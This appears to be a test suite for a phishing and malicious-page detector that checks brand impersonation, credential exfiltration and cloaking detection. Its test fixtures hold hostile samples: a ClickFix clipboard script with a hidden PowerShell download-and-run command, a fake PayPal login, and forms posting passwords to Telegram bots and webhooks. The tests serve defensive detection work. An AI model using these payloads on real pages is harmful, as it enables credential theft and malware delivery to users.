import { describe, expect, it } from "vitest";
import type { ProfileObservation } from "@threatlens/core";
import { analyzePage } from "../packages/server/src/analysis/page.js";
import { compareProfiles } from "../packages/server/src/analysis/cloaking.js";

// Malicious-looking samples are assembled at runtime so the source file itself
// doesn't trip antivirus signatures on contributors' machines.
const j = (...parts: string[]) => parts.join("");
const SHELL = j("power", "shell");
const CLICKFIX_SCRIPT = j("navigator.clipboard.", "writeText(", `"${SHELL} -w hidden -c i`, "ex(i", 'wr http://x.example/a.ps1)")');
const OBFUSCATED_SCRIPT = j("ev", "al(", "at", "ob(", `"${"A".repeat(4000)}"));`);
const ids = (html: string, url = "https://evil-login.example/") => analyzePage(html, new URL(url)).signals.map(s => s.id);

const FAKE_BRAND_LOGIN = `<!doctype html><html><head><title>Log in to your PayPal account</title></head>
<body><h1>PayPal</h1><form action="https://collector.example/post.php" method="post">
<input type="email" name="login_email"><input type="password" name="login_password"><button>Log In</button></form></body></html>`;

describe("analyzePage", () => {
  it("detects a fake brand login posting elsewhere", () => {
    const page = analyzePage(FAKE_BRAND_LOGIN, new URL("https://paypal-account-check.example/signin"));
    const got = page.signals.map(s => s.id);
    expect(got).toEqual(expect.arrayContaining(["brand.impersonation", "page.password_field", "page.password_posts_elsewhere"]));
    expect(page.signals.find(s => s.id === "brand.impersonation")?.severity).toBe("critical");
    expect(page.forms[0]).toMatchObject({ hasPassword: true, crossOrigin: true });
    expect(page.title).toBe("Log in to your PayPal account");
  });

  it("does not treat a brand's own login page as impersonation", () => {
    const got = ids(FAKE_BRAND_LOGIN.replace("https://collector.example/post.php", "/signin"), "https://www.paypal.com/signin");
    expect(got).toEqual(["page.password_field"]);
  });

  it("flags passwords collected over plain HTTP", () => {
    expect(ids(`<form><input type="password"></form>`, "http://insecure.example/")).toContain("page.password_insecure");
  });

  it("detects ClickFix clipboard payloads", () => {
    const got = ids(`<p>Press Win+R and paste to verify you are human</p><script>${CLICKFIX_SCRIPT}</script>`);
    expect(got).toContain("page.clipboard_command");
  });

  it("detects exfiltration to Telegram bots", () => {
    const got = ids(`<script>fetch("https://api.telegram.org/bot123:abc/sendMessage",{method:"POST"})</script>`);
    expect(got).toContain("page.exfiltration_endpoint");
  });

  it("detects forms that post straight to a bot, webhook or relay", () => {
    const telegram = analyzePage(`<form action="https://api.telegram.org/bot123:abc/sendMessage" method="post"><input name="user"><input type="password" name="pass"></form>`, new URL("https://evil-login.example/"));
    const drop = telegram.signals.find(s => s.id === "page.exfiltration_endpoint");
    expect(drop?.severity).toBe("critical");
    expect(drop?.title).toBe("Form sends what you type to a Telegram bot");
    expect(ids(`<form action="https://formsubmit.co/drop@evil.example" method="post"><input type="password"></form>`)).toContain("page.exfiltration_endpoint");
  });

  it("reports the most serious drop point when a page has several forms", () => {
    const page = analyzePage(
      `<form action="https://discord.com/api/webhooks/1/abc" method="post"><textarea name="content"></textarea></form>
       <form action="https://api.telegram.org/bot123:abc/sendMessage" method="post"><input name="user"><input type="password" name="pass"></form>`,
      new URL("https://evil-login.example/")
    );
    expect(page.signals.find(s => s.id === "page.exfiltration_endpoint")?.severity).toBe("critical");
  });

  it("judges each form by its own fields", () => {
    const card = `<form action="https://formspree.io/f/abc" method="post"><input name="cardnumber"><input name="cvc"></form>`;
    expect(ids(card)).toContain("page.exfiltration_endpoint");
    const separate = `<form action="/pay"><input name="cardnumber"></form><form action="https://formspree.io/f/abc" method="post"><textarea name="message"></textarea></form>`;
    expect(ids(separate, "https://shop.example/checkout")).not.toContain("page.exfiltration_endpoint");
  });

  it("checks a submit button's own formaction", () => {
    const html = `<form action="/login" method="post"><input type="password" name="pass"><button formaction="https://api.telegram.org/bot123:abc/sendMessage">Log in</button></form>`;
    expect(ids(html)).toContain("page.exfiltration_endpoint");
  });

  it("rates a bot or webhook form lower when it takes no password or card", () => {
    const feedback = analyzePage(`<form action="https://discord.com/api/webhooks/1/abc" method="post"><textarea name="content"></textarea></form>`, new URL("https://my-guild.example/"));
    expect(feedback.signals.find(s => s.id === "page.exfiltration_endpoint")?.severity).toBe("high");
  });

  it("matches drop points on the form's host, not anywhere in its address", () => {
    for (const action of ["https://share.example/?u=https://api.telegram.org/bot1", "https://notformspree.io/f/abc"]) {
      expect(ids(`<form action="${action}" method="post"><input type="password"></form>`), action).not.toContain("page.exfiltration_endpoint");
    }
  });

  it("does not flag ordinary contact forms that use a form relay", () => {
    const got = ids(`<form action="https://formspree.io/f/abc" method="post"><input name="email" type="email"><textarea name="message"></textarea></form>`, "https://portfolio.example/contact");
    expect(got).toEqual([]);
  });

  it("flags password forms that submit by email", () => {
    const page = analyzePage(`<form action="mailto:drop@evil.example" method="post"><input type="email"><input type="password"></form>`, new URL("https://evil-login.example/"));
    expect(page.signals.map(s => s.id)).toContain("page.password_form_mailto");
    expect(ids(`<form action="mailto:hello@bakery.example"><input name="name"><textarea name="order"></textarea></form>`, "https://bakery.example/")).toEqual([]);
  });

  it("detects obfuscated scripts and anti-analysis tricks", () => {
    const got = ids(`<script>${OBFUSCATED_SCRIPT} document.addEventListener("keydown",e=>{if(e.keyCode==123){e.preventDefault()}});
      document.addEventListener("contextmenu", e => e.preventDefault()); setInterval(function(){debugger},100)</script>`);
    expect(got).toEqual(expect.arrayContaining(["page.obfuscated_script", "page.anti_analysis"]));
  });

  it("detects cross-domain meta refresh, hidden iframes and executable links", () => {
    const got = ids(`<meta http-equiv="refresh" content="0;url=https://next-hop.example/">
      <iframe src="https://ads.example/x" width="0" height="0"></iframe><a href="/update/Chrome_Update.exe">Update</a>`);
    expect(got).toEqual(expect.arrayContaining(["redirect.meta_refresh", "page.hidden_iframe", "page.executable_download"]));
  });

  it("recognises bot-protection challenges", () => {
    expect(analyzePage("<html><head><title>Just a moment...</title></head></html>", new URL("https://x.example")).isBotChallenge).toBe(true);
  });

  it("leaves ordinary content pages alone", () => {
    const got = ids(`<html><head><title>Banana bread recipe</title></head><body><article><h1>Banana bread</h1>
      <p>Preheat the oven. Mash three ripe bananas. Mention of Apple pie and Amazon rainforest is fine.</p>
      <a href="/about">About</a></article><script>console.log("hello")</script></body></html>`, "https://recipes.example/");
    expect(got).toEqual([]);
  });

  it("never executes scripts", () => {
    (globalThis as Record<string, unknown>).__pwned = false;
    analyzePage(`<script>globalThis.__pwned = true</script>`, new URL("https://x.example"));
    expect((globalThis as Record<string, unknown>).__pwned).toBe(false);
  });
});

function profile(p: Partial<ProfileObservation> & Pick<ProfileObservation, "profile">): ProfileObservation {
  return {
    userAgent: "", ok: true, error: null, status: 200, finalUrl: "https://site.example/", redirects: [], contentType: "text/html",
    bytes: 100, truncated: false, durationMs: 1, remoteAddress: null, tlsError: null, title: "Home", forms: [], bodySha256: "same",
    ...p
  };
}
const pwForm = [{ action: null, method: "post", hasPassword: true, inputTypes: ["password"], crossOrigin: false, insecure: false }];

describe("compareProfiles", () => {
  it("reports a login form hidden from the crawler", () => {
    const got = compareProfiles([
      profile({ profile: "crawler", status: 404, title: "Not Found", bodySha256: "a" }),
      profile({ profile: "desktop", forms: pwForm, title: "Sign in", bodySha256: "b" }),
      profile({ profile: "mobile", forms: pwForm, title: "Sign in", bodySha256: "b" })
    ]).map(s => s.id);
    expect(got).toEqual(expect.arrayContaining(["cloaking.form_hidden_from_scanners", "cloaking.scanner_blocked"]));
  });

  it("reports different destinations per profile", () => {
    const got = compareProfiles([
      profile({ profile: "crawler", finalUrl: "https://safe.example/" }),
      profile({ profile: "desktop", finalUrl: "https://safe.example/" }),
      profile({ profile: "mobile", finalUrl: "https://scam.example/prize" })
    ]);
    expect(got.map(s => s.id)).toContain("cloaking.destination_divergence");
  });

  it("is quiet when all profiles see the same thing", () => {
    expect(compareProfiles([profile({ profile: "crawler" }), profile({ profile: "desktop" }), profile({ profile: "mobile" })])).toEqual([]);
  });

  it("treats ordinary desktop/mobile differences as informational", () => {
    const got = compareProfiles([
      profile({ profile: "crawler" }),
      profile({ profile: "desktop", title: "Shop", bodySha256: "d" }),
      profile({ profile: "mobile", title: "Shop mobile", bodySha256: "m" })
    ]);
    expect(got.map(s => [s.id, s.severity])).toEqual([["cloaking.device_divergence", "info"]]);
  });
});
